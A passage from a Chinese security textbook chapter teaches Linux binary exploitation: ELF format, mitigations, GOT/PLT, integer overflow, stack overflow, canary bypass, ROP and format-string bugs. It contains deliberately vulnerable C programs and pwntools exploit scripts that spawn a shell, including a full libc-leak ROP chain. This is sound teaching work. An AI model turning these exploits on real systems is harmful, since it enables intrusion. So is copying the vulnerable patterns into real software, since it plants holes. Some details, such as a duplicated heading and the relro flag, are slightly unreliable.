在 32 位 Linux 中，系统调用需要使用`int 0x80`（软中断指令）。执行该指令时，系统调用号存储在`EAX`中，系统调用的参数存储在`EBX`、`ECX`、`EDX`、`ESI`、`EDI`和`EBP`中。调用结果存储在`EAX`中。实际上，系统调用可以看作一种特殊的函数调用，它使用`int 0x80`代替`call`。与 32 位 Linux 相比，64 位 Linux 的系统调用指令变为`syscall`，传递参数的寄存器变为`RDI`、`RSI`、`RDX`、`R10`、`R8`和`R9`，并且系统调用号也发生了变化。图 6.3 展示了一个`read`系统调用的示例。

![图 6.3 read 系统调用示例](img/506531_1_En_6_Fig3_HTML.png)

Linux 目前有超过 300 个系统调用，随着内核版本的更新，数量未来可能还会增加，但与复杂的 Windows API 相比，它仍然很紧凑。你可以参考 Linux 帮助手册来查找每个系统调用的调用号和应传递的参数。

#### 6.1.3.2 ELF 文件结构

Linux 的可执行文件格式是`ELF`（可执行与可链接格式），类似于 Windows 的`PE`格式。`ELF`文件格式相对简单，PWNer 需要理解的最重要概念是`ELF`头、节（Section）和段（Segment）。

`ELF`头必须位于文件开头，表明这是一个`ELF`文件及其基本信息。它包含`ELF`魔数、程序的架构、程序的入口点等。可以使用命令`readelf –h`显示`ELF`头，通常用于查找程序的入口点。

`ELF`文件由节组成，用于存储各种数据。`ELF`文件的节用于存储多种不同的数据，包括：

*   `.text`节 – 存储程序的代码。
*   `.rdata`节 – 存储程序使用的不可修改的静态数据，例如字符串。
*   `.data`节 – 存储程序可修改的数据，例如全局变量。
*   `.bss`节 – 存储程序的可修改数据。与`.data`不同，`.bss`未初始化且不占用`ELF`空间。虽然`.bss`节存在于节头表中，但文件中没有对应的数据。当程序开始执行时，系统会请求一个内存单元并用作实际的`.bss`节。
*   `.plt`和`.got`节 – 当程序从动态链接库（`SO`文件）调用函数时，为了获取被调用函数的地址，需要这两个节。

由于`ELF`格式的可扩展性，可以创建自定义节。`ELF`可以包含许多与执行无关的信息，如程序版本、哈希值或符号调试信息。但是，操作系统在执行`ELF`程序时不会解析这些信息。需要解析的是`ELF`头和程序头表。解析`ELF`头的目的是确定程序的指令集架构、ABI 版本等系统支持信息是否被支持。然后 Linux 解析程序头表以确定要加载哪些段。程序头表是一个程序头结构体数组，每个结构体包含一个段的描述。与 Windows 类似，Linux 具有内存映射文件功能。当操作系统执行程序时，需要根据程序头表中的段信息将`ELF`文件的内容加载到内存中的特定位置。因此，每个头的内容包括段类型、加载到内存的地址、段长度、内存读/写属性等。

例如，存储代码的段的内存属性是可读和可执行，而存储数据的段是可读/写或只读等。请注意，某些段在`ELF`文件中可能没有对应的数据内容，例如未初始化的静态内存。操作系统并不关心每个段的内容，它只是加载这些段并将`PC`指针指向程序入口。




有人可能会对段（segment）和节（section）之间的关系和区别感到困惑，它们只是 ELF 文件中解释数据的两种形式。就像一个人拥有多重身份一样，ELF 同时使用段和节的格式来描述同一份数据，但侧重点不同。操作系统并不需要关心 ELF 中数据的具体功能，它只需要知道数据应该被加载到哪个内存地址以及内存的读写属性，因此它按段来划分数据。

编译器、调试器或 IDA 则需要知道数据代表什么，以便按节来解析和划分数据。通常，节比段划分得更细，例如`.text`、`rdata`等节常常被归入同一个段。节用于描述程序的附加信息，与程序的运行无关。因此，它们没有对应的段，也不会在程序执行期间被加载到内存中。

### 6.1.3.3 Linux 的漏洞缓解措施

现代操作系统使用多种手段来降低计算机遭受漏洞攻击的风险，这些手段统称为漏洞缓解措施。

1.  **NX**

    NX 保护，在 Windows 中也称为 DEP，通过现代操作系统的[内存保护单元](https://wenku.baidu.com/view/afec9dd1d15abe23482f4d70.html)（MPU）机制，以页为粒度设置程序内存的权限。NX 的基本规则是可写和可执行权限互斥。因此，在受 NX 保护的程序中无法执行 shellcode。所有可修改的内存都不可执行，所有可执行的代码数据都不可修改。GCC 默认启用 NX 保护，可以通过添加`-z execstack`参数来禁用它。

2.  **Stack Canary**

    栈金丝雀保护是专门为栈溢出攻击设计的一种保护机制。由于栈溢出攻击的目标是覆盖栈中函数的返回地址。金丝雀的思路是在函数开始执行前写入一个随机数据，并在函数返回前检查该值是否被更改。如果被更改，则认为发生了栈溢出。程序将直接终止。GCC 默认启用栈金丝雀保护，可以通过添加`-fno-stack-protector`参数来禁用它。

3.  **SLR（地址空间布局随机化）**

    ASLR 的目的是随机化栈地址和库的加载地址。这些地址之间是未映射的、不可读写和不可执行的内存。这样，即使攻击者布置了 shellcode 并能控制程序计数器（PC），shellcode 仍然无法执行，因为攻击者不知道地址。ASLR 是一种系统级保护机制，可以通过将`/proc/sys/kernel/randomize_va_space`的内容修改为零来禁用它。

4.  **PIE**

    与 ASLR 保护非常相似，PIE 保护的目的是使可执行程序 ELF 的加载地址随机化。因此，攻击者无法知道程序的加载地址，从而进一步提高了程序的安全性。在 GCC 中启用 PIE 的方法是添加参数`-fpic –pie`。较新版本的 GCC 默认启用 PIE，你可以使用`-no-pie`来禁用它。

5.  **Full Relro**

    Full Relro 保护与 Linux 下的延迟绑定（Lazy Binding）机制有关，其目的是禁用`.GOT.PLT`表和一些其他相关内存的读写权限，从而防止攻击者覆盖它。

    在 GCC 中启用 Full Relro 的方法是添加参数`-z relro`。

### 6.1.3.4 GOT 和 PLT 的作用

`.GOT.PLT`和`.PLT`通常存在于 ELF 文件中。ELF 在编译时无法知道`libc`被加载到何处。如果一个程序想要调用库中的某个函数，它必须使用`.GOT.PLT`和`.PLT`。

在图 6.4 中，调用`_printf`并非跳转到实际的`_printf`函数。由于程序在编译时无法确定`printf`函数的地址，调用指令实际上跳转到 PLT 表中的`_printf`条目。图 6.5 展示了 PLT 中对应的`_printf`项，ELF 中使用的所有外部库函数都会有一个对应的 PLT 项。

![](img/506531_1_En_6_Fig4_HTML.png)

图 6.4

示例代码

![](img/506531_1_En_6_Fig5_HTML.png)

图 6.5

PLT 代码

`.PLT`表也是一段从内存中取出地址并跳转的代码。这个地址是`_printf`的实际地址，而`_printf`函数实际地址的存放位置是在`.GOT.PLT`表中，如图 6.6 所示。

![](img/506531_1_En_6_Fig6_HTML.png)

图 6.6

`.GOT.PLT`代码

PLT 表实际上是一个函数指针数组，包含了 ELF 中使用的所有外部函数的地址。`.GOT.PLT`表的初始化由操作系统完成。

当然，由于 Linux 特殊的延迟绑定机制，PLT 表是在第一次调用函数时才初始化的。换句话说，`.GOT.PLT`表会在函数被调用后才存储该函数的真实地址。如果你对此感兴趣，可以参考一些相关信息。

那么，对于 PWN 来说，`.GOT.PLT`和`.PLT`的作用是什么呢？首先，PLT 可以直接调用一些外部函数，这在栈溢出中非常有用。其次，由于`.GOT.PLT`通常存储着`libc`中某个函数的地址，你可以通过读取`.GOT.PLT`来获取`libc`的地址，或者通过写入`.GOT.PLT`来控制程序的执行流程。

## 6.2 整数溢出

整数溢出是 PWN 中相对简单的内容。当然，这并不意味着整数溢出这个话题本身很简单，只是指整数溢出本身并不十分复杂。

### 6.2.1 整数运算

计算机无法存储无限大的整数，计算机中整数类型所表示的值是自然数的一个子集。例如，在一个 32 位的 C 程序中，`unsigned int`的长度是 32 位，能表示的最大数字是`0xffffffff`。如果你在这个数字上加 1，结果`0x100000000`将超出 32 位的范围，只会截取低 32 位，最终数字会变成 0。这就是无符号溢出。

计算机中有四种类型的整数溢出，以 32 位整数为例。

*   无符号溢出：无符号数`0xffffffff`加 1 变成 0。

*   无符号下溢：无符号数 0 减 1 变成`0xffffffff`。

*   有符号溢出：有符号正数`0x7fffffff`加 1 变成负数`0x80000000`（-2147483648）。

*   有符号下溢：有符号负数`0x80000000`减 1 变成正数`0x7fffffff`。

此外，有符号数和无符号数的直接转换可能导致整数大小突变。例如，有符号数-1 和无符号数`0xffffffff`在二进制上是相同的，直接转换两者可能导致程序出现非预期行为。

### 6.2.2 如何利用整数溢出

虽然整数溢出很简单，但利用起来并不简单。与栈溢出等内存破坏漏洞可以直接通过覆盖栈中的返回地址来利用不同，整数溢出通常需要经过一些转换才能被利用。有两种常见的转换类型。

1.  整数溢出转换为缓冲区溢出




整数溢出可以将一个小数字突变为一个大数字。例如，无符号下溢可以通过减法将一个表示缓冲区大小的数字变成一个非常大的整数，从而导致缓冲区溢出。另一种绕过长度检查的方法是输入负数，因为一些程序使用有符号数作为缓冲区的长度。大多数 API 使用无符号数表示长度，负数可能变成大的正数并导致溢出。

## 6.2 整数溢出

1.  整数溢出导致数组越界。

在 C 语言中，数组索引的操作是通过简单地将索引加到数组指针上来实现的，不会检查边界。因此，一个大的索引会访问数组之后的数据。如果索引是负数，它也会访问数组之前的内存。

通常，整数溢出导致数组越界更为常见。在数组索引期间，索引还会乘以数组元素的长度来计算元素的实际地址。在`int`类型数组的情况下，数组索引需要乘以 4 来计算偏移量。如果你通过传递一个负数来绕过边界检查，你可以访问数组之前的内存。然而，由于索引乘以 4，仍然可能索引到数组之后的数据，甚至整个内存空间。例如，要索引数组之后 0x1000 字节处的内容，你只需要传递负数–2147482624，其十六进制为 0x80000400。这个数字乘以元素长度 4，由于无符号整数的溢出，结果为 0x00001000。如你所见，数组越界比整数溢出导致缓冲区溢出更容易被利用。

## 6.3 栈溢出

栈是一种简单而经典的数据结构，它使用后进先出（FILO）的方法来访问栈中的数据。通常，最后压入栈的数据称为栈顶数据，其存储位置称为栈顶。将数据存入栈的操作称为压栈，从栈顶移除数据的操作称为出栈。

由于函数调用的顺序也是第一个被调用的函数最后返回，因此栈非常适合存储函数执行期间使用的临时数据。

目前，广泛使用的架构（`x86`、`ARM`、`MIPS`等）在指令级别支持栈操作，并设计有特殊寄存器来存储栈顶地址。在大多数情况下，将数据压入栈会导致栈顶从高内存地址向低地址增长。

### 6.3.1 栈溢出原理

栈溢出是缓冲区溢出的一种。函数的局部变量通常存储在栈上。如果这些缓冲区之一发生溢出，就称为栈溢出。栈溢出最经典的用途是覆盖函数的返回地址，从而劫持程序控制流。

在`x86`中，函数通常使用`call`指令调用，使用`ret`指令返回。当被调用函数返回时，它将执行`ret`指令。CPU 将弹出栈顶的数据并将其赋值给`EIP`寄存器。这个数据告诉被调用函数应该返回到哪里，称为返回地址。理想情况下，弹出的地址是之前`call`指令压入的地址。这允许程序返回到父函数并继续执行。编译器确保即使子函数修改了栈，它也能返回到正确的地址，它会将栈恢复到进入函数时的状态。

**示例 6.1**

```c
#include<stdio.h>
#include<unistd.h>
void shell() {
    system("/bin/sh");
}
void vuln() {
    char buf[10];
    gets(buf);
}
int main() {
    vuln();
}
```

使用以下命令编译示例 6.1 中的程序，禁用地址随机化和栈溢出保护。

```bash
gcc -fno-stack-protector stack.c -o stack -no-pie
```

当程序执行`ret`指令时，栈布局如图 6.7 所示。此时，保存在栈顶的 0x400579 是返回地址，执行`ret`指令后，程序将跳转到 0x400579 的位置。

![图 6.7 栈布局](img/506531_1_En_6_Fig7_HTML.png)

注意返回地址上方有一串 0x414141414141，这是我们刚刚输入的数据。由于`gets`函数不检查输入数据的长度，它可以增加输入长度直到覆盖返回地址。从图 6.7 可以看出，返回地址与第一个 A 之间的距离是 18 字节。如果你输入超过 19 个字节，返回地址将被覆盖。

使用 IDA 分析程序，我们知道`shell`函数位于 0x400537，我们的目标是让程序跳转到该函数，以便执行`system("/bin/sh")`来获取 shell。

为了向程序输入不可见字符（如地址），我们使用一个非常有用的工具，称为`pwntools`。

攻击脚本如下。

```python
#! /usr/bin/python
from pwn import * # 导入 pwntools 库
p = process('./stack') # 运行本地程序"stack"
p.sendline('a'*18+p64(0x400537))
##### 输入到进程中，并在末尾自动添加'
'。由于 x64 中的整数以小端序存储（低位存储在低地址）。
##### p64 函数会自动将 64 位整数 0x400537 转换为 8 字节字符串
# "\x37\x05\x40\x00\x00\x00\x00\x00\x00"。
p.interactive() # 切换到交互模式
```

使用 IDA 附加到进程，我们可以看到当执行到`ret`时，返回地址被覆盖为 0x400537。然后继续程序，它将跳转到`shell`函数并获取 shell（见图 6.8）。

![图 6.8 IDA 调试器窗口](img/506531_1_En_6_Fig8_HTML.png)

### 6.3.2 栈保护技术

栈溢出容易被利用，并且可能造成严重破坏。为了缓解由栈溢出引起的日益严重的安全问题，开发人员引入了 Canary 机制，可以检测栈溢出攻击。

过去，矿工进入矿井时会携带一只金丝雀，他们会观察金丝雀的状态来判断氧气水平。Canary 保护机制类似，通过在保存`rbp`的栈前插入一个随机数，这样如果攻击者利用栈溢出漏洞覆盖返回地址，Canary 也会被覆盖。编译器在`ret`指令前添加代码，检查 Canary 的值是否已更改。如果已更改，将抛出异常，中断程序以防止攻击。

然而，这种方法并不总是可靠的，如示例 6.2 所示。

**示例 6.2**

```c
#include<stdio.h>
#include<unistd.h>
void shell() {
    system("/bin/sh");
}
void vuln() {
    char buf[10];
    puts("input 1:");
    read(0, buf, 100);
    puts(buf);
    puts("input 2:");
    fgets(buf, 0x100, stdin);
}
int main() {
    vuln();
}
```

编译时启用栈保护。

```bash
gcc stack2.c -no-pie -fstack-protector-all -o stack2
```

当`vuln`函数进入时，它从`fs:28`取出 Canary 的值并放置在`rbp-8`。在函数返回之前，它将`rbp-8`中的值与`fs:28`中的值进行比较。如果已更改，它将调用`__stack_chk_fail`函数，该函数将输出错误消息并退出程序（见图 6.9 和 6.10）。

![图 6.9 vuln 代码段 1](img/506531_1_En_6_Fig9_HTML.png)

![图 6.10 vuln 代码段 2](img/506531_1_En_6_Fig10_HTML.png)



然而，程序在漏洞函数返回前会打印输入字符串，这可能会泄露栈上的金丝雀值并绕过检测。通过限制输入字符串的长度，可以泄露金丝雀值。由于金丝雀值的最低字节是`0x00`，需要发送一个额外的字符来覆盖`0x00`，以防止它被`0`截断。

```
>>> p=process('./stack2')
[x] Starting local process './stack2'
[+] Starting local process './stack2': pid 11858
>>> p.recv()
'input 1:\n'
>>> p.sendline('a'*10)
>>> p.recvuntil('a'*10+'\n') # Received the specified string
'aaaaaaaaa\n'
>>> canary = '\x00'+p.recv(7) # Receive 7 characters
>>> canary
'\x00\n\xb6`\xb8\x87\xe0i' # Leak canary
```

在下一次输入中，你可以将泄露的金丝雀值写回原地址，然后继续覆盖返回地址。

```
>>> shell_addr = p64(0x400677)
>>> p.sendline('a'*10+canary+p64(0)+p64(shell_addr))
>>> p.interactive()
[*] Switching to interactive mode
```

上述示例说明，即使编译器启用了金丝雀保护，在编写程序时仍需注意防止栈溢出。否则，它可能被攻击者利用，导致严重后果。

##### 1. 危险函数

通过查找危险函数，我们可以快速判断程序是否存在栈溢出漏洞。以下列出了一些常见的危险函数。

*   输入函数：`gets()`，读取一行直到字符`'\n'`，其中`'\n'`会被转换为`'\x00'`；`scanf()`，格式化字符串`%s`（`%s`不检查长度）；`vscanf()`，同上。
*   输出函数：`sprintf()`，将格式化内容写入缓冲区，但不检查缓冲区长度。
*   字符串函数：`strcpy()`，遇到`'\x00'`时停止，不检查长度，常导致单字节溢出（溢出一个空字节）；`strcat()`，同上。

##### 2. 可利用的栈溢出

通常有三种类型的可利用栈溢出。

*   ① 覆盖函数返回地址。
*   ② 覆盖存储在栈上的 BP 寄存器值。当函数被调用时，它会先保存栈指针，然后在返回时恢复它，如下所示（例如，在 x64 程序中）。

```
push rbp
mov rbp, rsp
leave ;equivalent to mov rsp, rbp pop rbp
ret
```

如果栈上的 BP 值被覆盖，函数返回后父函数的 BP 值将被改变。父函数的 SP 将不会指向修改后的 BP 位置，而是指向原始返回地址。

*   ③ 覆盖特定变量或地址的内容可能导致某些逻辑漏洞。

## 6.4 面向返回的编程

现代操作系统具有 MPU 机制，通过页面为进程设置内存权限。内存权限包括可读（R）、可写（W）和可执行（X）。一旦 CPU 在没有可执行权限的内存上执行代码，操作系统将立即终止程序。

根据漏洞缓解规则，程序中不存在同时具有可写和可执行权限的内存。无法通过修改程序的代码段或数据段来执行 shellcode。为了绕过漏洞缓解机制，有一种称为面向返回的编程（ROP）的攻击技术，它通过返回到程序中的特定指令序列来控制程序的执行流程。本节将描述如何利用该技术在存在漏洞的程序中实现任意指令的执行。

第 6.3 节描述了栈溢出的原理以及通过覆盖返回地址劫持程序控制流，并通过`ret`指令跳转到 shell 函数执行任意命令。然而，这样的 shell 函数不可能存在于程序中。可以利用以`ret`（`0xc3`）指令结尾的指令片段（gadget）来构建 ROP 链，从而实现任意代码执行。首先，在程序的可执行内存中找到所有`ret`指令，然后检查`ret`之前的字节是否包含有效指令。如果是，则将该代码片段标记为可用的 Gadget。找到一系列以`ret`结尾的此类指令后，将这些 Gadget 的地址按顺序放在栈上。在 Gadget 之后，`ret`指令会将 PC 带到栈顶的下一个 Gadget 地址。栈上的这一系列 Gadget 构成了一个 ROP 链，用于执行任意指令。

##### 1. 查找 gadget

理论上，ROP 是图灵完备的。以下类型的 Gadget 常用于漏洞利用。

*   将栈中的数据移动到寄存器，例如。

```
pop rax; ret;
```

*   系统调用，例如。

```
syscall; ret;
int 0x80; ret;
```

*   影响栈帧的 Gadget，例如。

```
leave; ret;
pop rbp; ret;
```

查找 Gadget 有一些方法，可以在程序中查找`ret`指令，并查看`ret`之前是否有期望的指令序列。也可以使用`ROPgadget`、`Ropper`等工具。

##### 2. 面向返回的编程



###### 示例 6.3

```c
#include<stdio.h>
#include<unistd.h>
int main() {
    char buf[10];
    puts("hello");
    gets(buf);
}
```

使用以下命令进行编译。

```bash
gcc rop.c -o rop -no-pie -fno-stack-protector
```

与之前的栈溢出示例不同，该程序中没有预配置可用于执行命令的函数。

首先，使用 `ROPgadget` 在此程序中查找 Gadget。

```bash
ROPgadget --binary rop
```

然后我们可以得到以下 Gadget。

```
gadgets information
============================================================
0x00000000004004ae : adc byte ptr [rax], ah ; jmp rax
0x0000000000400479 : add ah, dh ; nop dword ptr [rax + rax] ; ret
0x000000000040047f : add bl, dh ; ret
0x00000000004005dd : add byte ptr [rax], al ; add bl, dh ; ret
0x00000000004005db : add byte ptr [rax], al ; add byte ptr [rax], al ; add bl, dh ; ret
0x000000000040055d : add byte ptr [rax], al ; add byte ptr [rax], al ; leave ; ret
0x00000000004005dc : add byte ptr [rax], al ; add byte ptr [rax], al ; ret
0x000000000040055e : add byte ptr [rax], al ; add cl, cl ; ret
0x000000000040055f : add byte ptr [rax], al ; leave ; ret
0x00000000004004b6 : add byte ptr [rax], al ; pop rbp ; ret
0x000000000040047e : add byte ptr [rax], al ; ret
0x00000000004004b5 : add byte ptr [rax], r8b ; pop rbp ; ret
0x000000000040047d : add byte ptr [rax], r8b ; ret
0x0000000000400517 : add byte ptr [rcx], al ; pop rbp ; ret
0x0000000000400560 : add cl, cl ; ret
0x0000000000400518 : add dword ptr [rbp - 0x3d], ebx ; nop dword ptr [rax + rax] ; ret
0x0000000000400413 : add esp, 8 ; ret
0x0000000000400412 : add rsp, 8 ; ret
0x0000000000400478 : and byte ptr [rax], al ; hlt ; nop dword ptr [rax + rax] ; ret
0x0000000000400409 : and byte ptr [rax], al ; test rax, rax ; je 0x400419 ; call rax
0x00000000004005b9 : call qword ptr [r12 + rbx*8]
0x00000000004005ba : call qword ptr [rsp + rbx*8]
0x0000000000400410 : call rax
0x00000000004005bc : fmul qword ptr [rax - 0x7d] ; ret
0x000000000040047a : hlt ; nop dword ptr [rax + rax] ; ret
0x000000000040040e : je 0x400414 ; call rax
0x00000000004004a9 : je 0x4004c0 ; pop rbp ; mov edi, 0x601038 ; jmp rax
0x00000000004004eb : je 0x400500 ; pop rbp ; mov edi, 0x601038 ; jmp rax
0x00000000004004b1 : jmp rax
0x0000000000400561 : leave ; ret
0x0000000000400512 : mov byte ptr [rip + 0x200b1f], 1 ; pop rbp ; ret
0x000000000040055c : mov eax, 0 ; leave ; ret
0x00000000004004ac : mov edi, 0x601038 ; jmp rax
0x00000000004005b7 : mov edi, ebp ; call qword ptr [r12 + rbx*8]
0x00000000004005b6 : mov edi, r13d ; call qword ptr [r12 + rbx*8]
0x00000000004004b3 : nop dword ptr [rax + rax] ; pop rbp ; ret
0x000000000040047b : nop dword ptr [rax + rax] ; ret
0x00000000004004f5 : nop dword ptr [rax] ; pop rbp ; ret
0x0000000000400515 : or esp, dword ptr [rax] ; add byte ptr [rcx], al ; pop rbp ; ret
0x00000000004005b8 : out dx, eax ; call qword ptr [r12 + rbx*8]
0x00000000004005cc : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x00000000004005ce : pop r13 ; pop r14 ; pop r15 ; ret
0x00000000004005d0 : pop r14 ; pop r15 ; ret
0x00000000004005d2 : pop r15 ; ret
0x00000000004004ab : pop rbp ; mov edi, 0x601038 ; jmp rax
0x00000000004005cb : pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x00000000004005cf : pop rbp ; pop r14 ; pop r15 ; ret
0x00000000004004b8 : pop rbp ; ret
0x00000000004005d3 : pop rdi ; ret
0x00000000004005d1 : pop rsi ; pop r15 ; ret
0x00000000004005cd : pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret
0x0000000000400416 : ret
0x000000000040040d : sal byte ptr [rdx + rax - 1], 0xd0 ; add rsp, 8 ; ret
0x00000000004005e5 : sub esp, 8 ; add rsp, 8 ; ret
0x00000000004005e4 : sub rsp, 8 ; add rsp, 8 ; ret
0x00000000004005da : test byte ptr [rax], al ; add byte ptr [rax], al ; add byte ptr [rax], al ; ret
0x000000000040040c : test eax, eax ; je 0x400416 ; call rax
0x000000000040040b : test rax, rax ; je 0x400417 ; call rax
Unique gadgets found: 58
```

该程序很小，只有少量的 Gadget。没有可用于执行系统调用的 `syscall` Gadget，因此很难实现任意代码执行。但是，你可以找到一种方法来获取某些动态库（例如 `libc`）的加载地址，然后使用 `libc` 中的 Gadget 构建一个可以执行任意代码的 ROP。

当程序调用库函数时，它会读取 GOT 表中对应函数的地址，然后跳转到该地址（参见图 6.11）。因此，我们可以使用 `puts` 函数来打印库函数的地址。然后，从 `libc` 加载基地址中减去该库函数的偏移量，以计算 `libc` 基地址。

![图 6.11](img/506531_1_En_6_Fig11_HTML.png)

图 6.11

`puts` 的 `.PLT`

程序中的 GOT 表如图 6.12 所示。`puts` 函数的地址存储在 `0x601018`。如果调用 `puts(0x601018)`，将会打印出 `libc` 中 `puts` 函数的地址。

```python
>>> from pwn import *
>>> p=process('./rop')
[x] Starting local process './rop'
[+] Starting local process './rop': pid 4685
>>> pop_rdi = 0x4005d3
>>> puts_got = 0x601018
>>> puts = 0x400430
>>> p.sendline('a'*18+p64(pop_rdi)+p64(puts_got)+p64(puts))
>>> p.recvuntil('\n')
'hello\n'
>>> addr = u64(p.recv(6).ljust(8,'\x00'))
>>> hex(addr)
'0x7fcd606e19c0'
```

![图 6.12](img/506531_1_En_6_Fig12_HTML.png)

图 6.12

`puts` 的 `.GOT.PLT`

根据 `puts` 函数在 `libc` 中的偏移量，你可以计算出 `libc` 在内存中的基地址。然后使用 `libc` 中的 Gadget 执行 `system("/bin/sh")` 来获取 shell。这可以通过 `syscall` 来完成。调用 `system` 函数的方法与之前类似，因此我们将在此处使用系统调用来演示。

通过查询系统调用表，你可以看到 `execve` 的系统调用号是 59，如果你想执行任何命令，需要将参数设置为以下内容。

```c
execve("/bin/sh", 0, 0)
```

字符串 `"/bin/sh"` 可以在 `libc` 中找到，不需要构造。

虽然不能直接重写寄存器中的数据。我们可以通过 `pop` 指令的 Gadget 写入寄存器。在此示例中，需要的寄存器是 `RAX`、`RDI`、`RSI`、`RDX`，你可以在 `libc` 中找到所需的 Gadget。

```
0x00000000000439c8 : pop rax ; ret
0x000000000002155f : pop rdi ; ret
0x0000000000023e6a : pop rsi ; ret
0x0000000000001b96 : pop rdx ; ret
0x00000000000d2975 : syscall ; ret
```

泄露库函数地址后，下一步是控制程序返回到 `main` 函数，以便我们可以输入新的 ROP 链来实现任意代码执行。

完整脚本如下。

```python
from pwn import *
p=process('./rop')
elf=ELF('./rop')
libc = elf.libc
pop_rdi = 0x4005d3
puts_got = 0x601018
puts = 0x400430
main = 0x400537
rop1 = "a"*18
rop1 += p64(pop_rdi)
rop1 += p64(puts_got)
rop1 += p64(puts)
rop1 += p64(main)
p.sendline(rop1)
p.recvuntil('\n')
addr = u64(p.recv(6).ljust(8,'\x00')))
libc_base = addr - libc.symbols['puts']
info("libc:0x%x",libc_base)
pop_rax = 0x00000000000439c8 + libc_base
pop_rdi = 0x000000000002155f + libc_base
pop_rsi = 0x0000000000023e6a + libc_base
pop_rdx = 0x0000000000001b96 + libc_base
syscall = 0x00000000000d2975 + libc_base
binsh = next(libc.search("/bin/sh"),) + libc_base
##### 在 libc 中搜索字符串 "/bin/sh" 的地址。
rop2 = "a"*18
rop2 += p64(pop_rax)
rop2 += p64(59)
rop2 += p64(pop_rdi)
rop2 += p64(binsh)
rop2 += p64(pop_rsi)
rop2 += p64(0)
rop2 += p64(pop_rdx)
rop2 += p64(0)
rop2 += p64(syscall)
p.recvuntil("hello\n")
p.sendline(rop2)
p.interactive()
```

ROP 的基本介绍如上所述。你可以按照上面的示例，在调试器中单步跟踪 ROP 的执行，这将使你更好地理解 ROP。更高级的 ROP 用法，例如循环选择，需要根据特定条件修改 `RSP` 值来实现。你可以自己尝试一下。

## 6.5 格式化字符串漏洞

### 6.5.1 格式化字符串漏洞基础




C 语言中常用的格式化函数如下：
`int printf(const char *format, ...) ;`
`int fprintf(FILE *stream, const char *format, ...) ;`
`int sprintf(char *str, const char *format, ...) ;`
`int snprintf(char *str, size_t size, const char *format, ...) ;`

它们的使用方式类似。本节以`printf`为例。在 C 语言中，`printf`的用法是：
`printf("%s\n", "hello world!");`
`printf("number:%d\n", 1);`

格式字符串中包含`%d`、`%s`等占位符。函数的第一个参数是格式字符串，占位符用于指定输出参数值的格式。

占位符的语法如下：
`%[parameter][flags][field width][.precision][length]type`

`parameter`可以被忽略，或者是`"n$"`，其中`n`表示将传递第几个参数。

标志（flags）可以包括：
*   `+` – 表示数字的符号`+`或`-`，默认忽略正号，仅适用于数值类型。
*   空格 – 如果数字没有符号或输出长度为 0，则在有符号数字的输出前添加一个空格。
*   `-` – 左对齐，默认输出为右对齐。
*   `#` – 对于`'g'`和`'G'`，不移除精度后的尾随零；对于`'f'`、`'F'`、`'e'`、`'E'`、`'g'`、`'G'`，总是输出小数点；对于`'o'`、`'x'`、`'X'`，在非零值前输出前缀`0`、`0x`和`0X`以表示数制。
*   `0` – 在宽度选项前，表示输出将用 0 填充。

字段宽度（field width）表示输出的最小宽度，用于在输出时填充固定宽度。如果输出的实际长度小于字段宽度，则根据左对齐或右对齐进行填充，`'-'`被解释为左对齐标志。如果字段宽度设置为`"*"`，则对应参数的值就是当前字段宽度。

精度（precision）通常指定输出的最大长度，具体取决于特定的格式化类型。
*   对于`d`、`i`、`u`、`x`、`o`等整数值，表示在左侧用 0 填充不足的缓冲区。
*   对于`a`、`A`、`e`、`E`、`f`和`F`等浮点值，表示小数点右侧显示的位数。
*   对于`g`和`G`，表示有效数字的最大位数。
*   对于字符串类型`s`，表示输出的最大长度。

如果字段宽度设置为`"*"`，则对应参数的值就是当前精度的字段宽度。

长度（length）表示浮点数或整数参数的长度。
*   `hh` – 匹配`int8`大小（1 字节）的整数参数。
*   `h` – 匹配`int16`大小（2 字节）的整数参数。
*   `l` – 对于整数匹配`long`大小的整数参数，对于浮点数匹配`double`大小，对于字符串`s`匹配`wchar_t`指针，对于字符`c`匹配`wint_t`。
*   `ll` – 匹配`long long`大小的整数参数。
*   `L` – 匹配`long double`大小的整数参数。
*   `z` – 匹配`size_t`大小的整数参数。
*   `j` – 匹配`intmax_t`大小的整数参数。
*   `t` – 匹配`ptrdiff_t`大小的整数参数。

类型（type）表示如下：
*   `d`, `i` – 有符号十进制`int`值。
*   `u` – 十进制无符号`int`值。
*   `f`, `F` – 十进制`double`值。
*   `e`, `E` – `double`值，十进制形式`"[-]d.ddd e[+/-]ddd"`。
*   `g`, `G` – `double`数值，根据数值大小自动选择`f`或`e`格式。
*   `x`, `X` – 十六进制无符号`int`值。
*   `o` – 八进制无符号`int`值。
*   `s` – 以`\x00`结尾的字符串。
*   `c` – `char`类型的字符。
*   `p` – `void *`指针值。
*   `a` – `double`的十六进制表示，即`"[-]0xh.hhhhh p±d"`，指数部分为十进制形式。
*   `n` – 将已成功输出的字符数写入对应参数指定的地址。
*   `%` – 字符`'%'`，不接受任何标志、宽度、精度或长度。

如果`printf`的格式字符串可以被控制，`printf`函数将从与格式字符串对应的寄存器或栈中读取和写入数据。这很容易导致读写任意地址。

### 6.5.2 基本格式字符串漏洞利用

格式字符串漏洞允许任意读写。由于函数参数通过栈传递，可以使用`"%X$p"`（`X`是任意正整数）来泄露栈内容。此外，如果你能控制栈上的数据，可以预先将要泄露的地址放在栈上，然后使用`"%X$s"`将该地址作为字符串输出。

此外，由于`"%n"`将已成功输出的字符数写入参数指定的地址。你可以预先将要覆盖的地址放在栈上。然后使用`"%Yc%X$n"`（`Y`是要写入的数据）来实现任意内存写入。

示例 6.4
```c
#include<stdio.h>
#include<unistd.h>
int main() {
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    setbuf(stderr, 0);
    while(1) {
        char format[100];
        puts("input your name:");
        read(0, format,100);
        printf("hello");
        printf(format);
    }
    return 0;
}
```
使用以下命令编译示例 6.4 中的程序。
`gcc fsb.c -o fsb -fstack-protector-all -pie -fPIE -z lazy`

当我们在`printf(format)`处中断时，可以设置`RSP`恰好是我们输入的字符串的地址。因此，它是第 6 个参数（64 位 Linux 的前 5 个参数和格式化字符串通过寄存器传递）。然后我们输入`"AAAAAAAAA%6$p"`。
```
$ . /fsb
input your name:AAAAAAAA%6$p
hello AAAAAAAAAA0x4141414141414141
```
程序将`"AAAAAAAA"`输出为指针变量，我们可以先利用这一点进行信息泄露。

栈中包含`__libc_start_main`的地址（见图 6.13），我们可以通过减去偏移量来计算`libc`的基地址。
```
$ . /fsb
input your name:%17$p%21$p
hello 0x559ac59416d00x7f1b57374b97
```
